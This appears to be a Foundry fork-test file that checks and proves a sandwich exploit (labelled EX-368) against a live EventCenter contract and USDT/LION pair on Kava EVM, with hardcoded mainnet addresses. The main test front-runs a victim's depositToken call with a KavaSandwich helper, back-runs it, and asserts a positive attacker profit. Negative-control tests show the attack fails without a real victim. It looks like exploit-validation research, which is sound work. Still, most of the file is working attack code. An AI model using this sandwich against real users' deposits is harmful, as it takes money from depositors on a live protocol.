// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

import "forge-std/Test.sol";
import {KavaSandwich} from "../src/KavaSandwich.sol";

interface IERC20F {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IPairF {
    function getReserves() external view returns (uint112, uint112, uint32);
    function token0() external view returns (address);
    function token1() external view returns (address);
    function getAmountOut(uint256, address) external view returns (uint256);
    function swap(uint256, uint256, address, bytes calldata) external;
}

interface IEventCenterF {
    function depositToken(uint256 amount, address token) external;
    function withdraw(uint256 amount) external;
    function userInfo(address) external view returns (bool,uint256,uint256,uint256,uint256,uint256,uint256,bool);
}

/// @notice Fresh-pin fork test for EX-368 at Kava EVM block 24179200.
///         Run with:
///         forge test --fork-url "$KAVA_RPC_URL" --fork-block-number 24179200 -vvv
contract KavaFreshForkTest is Test {
    uint256 constant PIN = 24179200;
    address constant EC = 0xa07deE8FF35fE2e2961a7e1006EAdA98E24aE82E;
    address constant LION = 0x990e157fC8a492c28F5B50022F000183131b9026;
    address constant USDT = 0x919C1c267BC06a7039e03fcc2eF738525769109c;
    address constant PAIR = 0xa3c6a2f6d67354f43A0b5eC9E46467822750968C;
    bytes32 constant EC_IMPL_HASH =
        0x01d815f55a25f0ea4c92bfca429efa7300f4860086bb114b8b294e3adfe7bb67;
    bytes32 constant EC_PROXY_HASH =
        0x13a09e8662be97d480bce3134e76708d34c6142af963477d0ed0069e67d7e1df;
    address constant EC_IMPL = 0x62aC688aa6A6937A2f728E9baC0c6154824E1994;

    IERC20F usdt = IERC20F(USDT);
    IERC20F lion = IERC20F(LION);
    IPairF pair = IPairF(PAIR);
    IEventCenterF ec = IEventCenterF(EC);

    function setUp() public {
        require(block.number == PIN, "fork block != 24179200");
    }

    function _creditUsdt(address who, uint256 amount) internal {
        deal(USDT, who, amount);
        require(usdt.balanceOf(who) == amount, "deal USDT failed");
    }

    function _creditLion(address who, uint256 amount) internal {
        deal(LION, who, amount);
        require(lion.balanceOf(who) == amount, "deal LION failed");
    }

    function _ecBalance(address who) internal view returns (uint256 b) {
        (, , , , , b, , ) = ec.userInfo(who);
    }

    function test_fresh_state_and_lion_tax() public {
        assertEq(block.chainid, 2222, "chain id");
        assertEq(keccak256(EC_IMPL.code), EC_IMPL_HASH, "EC impl codehash");
        assertEq(keccak256(EC.code), EC_PROXY_HASH, "EC proxy codehash");
        assertEq(pair.token0(), USDT, "token0");
        assertEq(pair.token1(), LION, "token1");
        (uint112 r0, uint112 r1, ) = pair.getReserves();
        emit log_named_uint("pin_reserve_usdt_raw6", r0);
        emit log_named_uint("pin_reserve_lion_raw18", r1);
        require(r0 == 9_638_921_871 && r1 == 1_156_643_312_389_432_468_144_316, "unexpected pin reserves");

        // Measure LION transfer tax on a plain wallet -> pair transfer.
        address a = address(0xA11CE100);
        _creditLion(a, 10_000 ether);
        uint256 pairBefore = lion.balanceOf(PAIR);
        vm.prank(a);
        require(lion.transfer(PAIR, 10_000 ether), "lion transfer");
        uint256 received = lion.balanceOf(PAIR) - pairBefore;
        emit log_named_uint("lion_sent_10000e18", 10_000 ether);
        emit log_named_uint("lion_pair_received", received);
        assertEq(received, 9_500 ether, "expected 5% LION transfer tax");
    }

    function test_usdt_transfer_behavior() public {
        // Direct transfer fee check for Kava USDT
        _creditUsdt(address(this), 1000e6);
        address r = address(0xB0B0B0B0);
        uint256 beforeR = usdt.balanceOf(r);
        require(usdt.transfer(r, 1000e6), "usdt transfer");
        emit log_named_uint("usdt_sender_left", usdt.balanceOf(address(this)));
        emit log_named_uint("usdt_receiver_delta", usdt.balanceOf(r) - beforeR);
        emit log_named_uint("pair_usdt_balance_vs_reserve", usdt.balanceOf(PAIR));
        emit log_named_uint("pair_lion_balance_vs_reserve", lion.balanceOf(PAIR));
    }

    function test_usdt_to_pair_and_contract_fee() public {
        _creditUsdt(address(this), 2000e6);
        uint256 p0 = usdt.balanceOf(PAIR);
        require(usdt.transfer(PAIR, 1000e6), "to pair");
        emit log_named_uint("pair_delta_from_1000e6", usdt.balanceOf(PAIR) - p0);
        address c = address(new Receiver());
        uint256 c0 = usdt.balanceOf(c);
        require(usdt.transfer(c, 500e6), "to contract");
        emit log_named_uint("contract_delta_from_500e6", usdt.balanceOf(c) - c0);
    }

    function test_baseline_depositToken_1000usdt() public {
        address victim = address(0x71C71A11);
        _creditUsdt(victim, 1000e6);
        vm.startPrank(victim);
        usdt.approve(EC, type(uint256).max);
        ec.depositToken(1000e6, USDT);
        vm.stopPrank();
        uint256 credited = _ecBalance(victim);
        emit log_named_uint("baseline_victim_lion_credited", credited);
        assertGt(credited, 0, "no LION credited");
    }

    function test_no_victim_roundtrip_loses() public {
        address attacker = address(0xA77ACCE1);
        _creditUsdt(attacker, 500e6);
        KavaSandwich helper = new KavaSandwich();
        // operator is this test contract; use helper directly with this contract as operator
        _creditUsdt(address(this), 500e6);
        usdt.approve(address(helper), 500e6);
        uint256 outLion = helper.frontRun(500e6);
        emit log_named_uint("no_victim_front_lion_out", outLion);
        uint256 beforeBack = usdt.balanceOf(address(this));
        uint256 outUsdt = helper.backRun(0);
        emit log_named_uint("no_victim_back_usdt_out", outUsdt);
        emit log_named_uint("no_victim_usdt_loss", 500e6 - (usdt.balanceOf(address(this)) - beforeBack + 0));
        // this contract had 0 USDT before front; after front 0; after back outUsdt
        emit log_named_uint("no_victim_final_usdt", usdt.balanceOf(address(this)));
        assertLt(usdt.balanceOf(address(this)), 500e6, "no-victim roundtrip must lose");
    }

    function test_sandwich_500usdt_victim_1000usdt() public {
        address victim = address(0x71C71A11);
        emit log_named_uint("pair_usdt_balance_at_test_start", usdt.balanceOf(PAIR));
        _creditUsdt(victim, 1000e6);
        _creditUsdt(address(this), 500e6);
        emit log_named_uint("pair_usdt_balance_after_deals", usdt.balanceOf(PAIR));
        KavaSandwich helper = new KavaSandwich();
        usdt.approve(address(helper), 500e6);

        uint256 frontOut = helper.frontRun(500e6);
        emit log_named_uint("helper_usdt_after_front", usdt.balanceOf(address(helper)));
        emit log_named_uint("test_usdt_after_front", usdt.balanceOf(address(this)));
        emit log_named_uint("front_usdt_in", 500e6);
        emit log_named_uint("front_lion_out", frontOut);
        {
            (uint112 a0, uint112 a1, ) = pair.getReserves();
            emit log_named_uint("reserve_usdt_after_front", a0);
            emit log_named_uint("reserve_lion_after_front", a1);
            emit log_named_uint("balance_usdt_after_front", usdt.balanceOf(PAIR));
            emit log_named_uint("balance_lion_after_front", lion.balanceOf(PAIR));
        }

        vm.startPrank(victim);
        usdt.approve(EC, type(uint256).max);
        ec.depositToken(1000e6, USDT);
        vm.stopPrank();
        emit log_named_uint("victim_lion_credited", _ecBalance(victim));
        {
            (uint112 a0, uint112 a1, ) = pair.getReserves();
            emit log_named_uint("reserve_usdt_after_victim", a0);
            emit log_named_uint("reserve_lion_after_victim", a1);
        }

        uint256 lionBeforeBack = helper.lionBought();
        uint256 usdtOut = helper.backRun(0);
        uint256 netLi = lionBeforeBack * 95 / 100;
        emit log_named_uint("back_lion_sent_raw", lionBeforeBack);
        emit log_named_uint("back_lion_net_expected_raw", netLi);
        emit log_named_uint("back_usdt_out", usdtOut);
        uint256 finalUsdt = usdt.balanceOf(address(this));
        emit log_named_uint("attacker_final_usdt", finalUsdt);
        emit log_named_uint("attacker_profit_usdt_raw6", finalUsdt - 500e6);
        assertGt(finalUsdt, 500e6, "expected positive conditional sandwich profit");
    }

    /// @notice Negative control: attacker tries to manufacture the "victim" by calling
    ///         depositToken themselves. Total value must not exceed starting USDT.
    function test_self_deposit_cannot_manufacture_profit() public {
        _creditUsdt(address(this), 1500e6);
        KavaSandwich helper = new KavaSandwich();
        usdt.approve(address(helper), 500e6);
        helper.frontRun(500e6);

        usdt.approve(EC, type(uint256).max);
        ec.depositToken(1000e6, USDT);
        uint256 internalLion = _ecBalance(address(this));
        emit log_named_uint("self_deposit_lion_credited", internalLion);
        ec.withdraw(internalLion);
        uint256 withdrawnLion = lion.balanceOf(address(this));
        emit log_named_uint("self_deposit_withdrawn_lion", withdrawnLion);
        require(withdrawnLion > 0, "no LION after withdraw");
        // Consolidate withdrawn LION into the helper so the back-run sells ALL LION.
        require(lion.transfer(address(helper), withdrawnLion), "lion to helper");

        helper.backRun(0);
        uint256 finalUsdt = usdt.balanceOf(address(this));
        uint256 leftoverLion = lion.balanceOf(address(this));
        emit log_named_uint("self_deposit_final_usdt", finalUsdt);
        emit log_named_uint("self_deposit_leftover_lion", leftoverLion);
        emit log_named_uint("self_deposit_loss_usdt_raw6", 1500e6 - finalUsdt);
        assertEq(leftoverLion, 0, "leftover LION");
        assertLt(finalUsdt, 1500e6, "self-manufactured trigger must lose");
    }
}

contract Receiver {}
